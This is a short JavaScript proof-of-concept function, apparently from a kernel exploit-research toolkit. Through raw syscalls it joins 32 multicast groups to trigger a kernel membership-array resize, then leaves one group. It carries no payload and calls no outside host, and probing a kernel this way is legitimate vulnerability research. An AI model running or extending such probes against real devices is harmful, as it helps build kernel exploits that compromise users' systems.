// Fill the IPv4 membership array (31) and trigger the 31->63 imo_grow on the
// 32nd join; then leave one group. Low risk: no allocation failure is forced.
function poc_run() {
  const t = native_context.targets;
  const base = malloc(32 * 8);
  const calls = [{ rax: 0x61, address: t.syscall_wrapper, args: [2, 2, 0], tag: 'sock4' }];
  for (let i = 0; i < 32; i++) {
    const mr = base + i * 8;
    write32(mr, 0x010101ef + i * 0x01000000); // 239.1.1.(1+i)
    write32(mr + 4, 0x0100007f);              // 127.0.0.1
    calls.push({ rax: 0x69, address: t.syscall_wrapper, args: [5, 0, 0x80000c, mr, 8], tag: 'j' + i });
  }
  calls.push({ rax: 0x69, address: t.syscall_wrapper, args: [5, 0, 0x80000d, base, 8], tag: 'leave0' });
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
  return calls;
}
